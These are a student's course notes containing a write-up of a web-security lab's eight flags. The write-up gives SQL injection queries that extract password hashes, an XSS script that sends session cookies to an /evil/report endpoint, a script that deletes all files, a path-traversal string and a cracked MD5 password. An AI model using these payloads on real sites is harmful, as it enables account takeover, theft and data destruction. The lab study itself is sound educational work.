Keystore → secure pointer to public keys → for other people to encrypt/decrypt

Datastore → all data storage

File

- user + password (all asymmetric)
    - create public key (send to keystore)
    - create secret key (keep locally)
    - create public signing key (send to keystore)
    - create secret signing key (keep locally)

LoadFile

- pointers to file

StoreFile

- store new file
- new pointer

AppendFile

- updating message



# Lecture 17 - text



text

# Lecture 18 - text



text

# Project 3 Design Doc

# Flag 1: dev

I found within hardcoded in the html files using inspect elements is commented out as

"Demo Login/Password: Username = 'dev', Password = 'we-love-security'"

- username: "dev"
- password: "we-love-security"

never hard code information

# Flag 2: ip.txt

Found out that ip.txt already exists in cs161 by sharing a file then renaming to ip.txt says

"Internal server error: UNIQUE constraint failed: files.username, files.filename"

So instead or alternatively

- upload file with 161.161.161.161 → rename file to ip.txt → share to cs161

# Flag 3: shomil

Inside file search able to SQL Injection to return hash for a user based on the given table, then returns a MD5 hash as a file name

```javascript
'UNION SELECT md5_hash FROM users WHERE username='shomil' --
```

hash → 7f3af3a3ffd282bc516d4c45efa9112d

Internal server error: near "shomil": syntax error

# Flag 4: nicholas

Session token found in cookies, every user has a unique session token. Using SQL Injection into session_tokens to find session_tokens for different user

session_token → /HMrBWSCPaifkEHsMAIOfQ==

Inject/replace into session_tokens in cookies under storage tab

```javascript
'UNION SELECT username FROM users WHERE username='nicholas' --
```

# Flag 5: cs161

XSS Vulnerability similar to Flag3, we know a that file names are read through a script so modify the file name, the code sent the documents cookie read by cs161 directly to evil/report/

- rename file that is shared to cs161 to

```javascript
<script>fetch('/evil/report?message='+document.cookie)</script> 
```

- injected which sent cookie token to /evil/report → then showed up in /evil/logs as

```javascript
Thursday, 16-Apr-26 03:22:23 UTC	: hello1234
Thursday, 16-Apr-26 03:20:36 UTC	: session_token=oKfT6Ld3CBUJEGlpMFlwiQ==
Thursday, 16-Apr-26 03:20:33 UTC	: session_token=this-is-the-very-secure-session-token-for-cs161
```

# Flag 6: delete

Inject into search file, returns delete all files based on direct injection script. using the script plus post makes run the command to delete all files across site.

```javascript
<script>fetch("https://box.cs161.org/site/deleteFiles",{method:"POST"})</script>
```

# Flag 7: admin

Find admin since we know the names are not admin, we find the last admin then we use the hash given and decode online using MD5 and returns "helloworld"

```javascript
'UNION SELECT username FROM users WHERE username NOT IN ('shomil', 'nicholas', 'dev', 'cs161', 'nathan') LIMIT 1 --
// returns uboxadmin
'UNION SELECT md5_hash FROM users WHERE username='uboxadmin' --
// get hash from admin
fc5e038d38a57032085441e7fe7010b0 
// -> translated MD5 hash to "helloworld"
```

Requests per minute = 31

You IP Addr = 172.17.0.1:39114

You User Agent Header = Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:149.0) Gecko/20100101 Firefox/149.0

TCP Stats = [{"protocol":"tcp","stats":{"ActiveOpens":12936,"AttemptFails":0,"CurrEstab":5,"EstabResets":3,"InCsumErrors":0,"InErrs":0,"InSegs":1857982,"MaxConn":-1,"OutRsts":3,"OutSegs":2080133,"PassiveOpens":130809,"RetransSegs":111,"RtoAlgorithm":1,"RtoMax":120000,"RtoMin":200}}]

IO Stats = [{"name":"all","bytesSent":622913713,"bytesRecv":413835476,"packetsSent":1869587,"packetsRecv":1889615,"errin":0,"errout":0,"dropin":0,"dropout":0,"fifoin":0,"fifoout":0}]

CPU Stats = [{"cpu":"cpu-total","user":378722.5,"system":48185.3,"idle":4070503.5,"nice":179.1,"iowait":4883.0,"irq":0.0,"softirq":1226.1,"steal":10010.1,"guest":0.0,"guestNice":0.0}]

# Flag 8: config

```javascript
%2E%2E%2Fconfig%2Fconfig.yml
../config/config.yml
```

# Lecture 19 - text



text

# Lecture 20 - text



text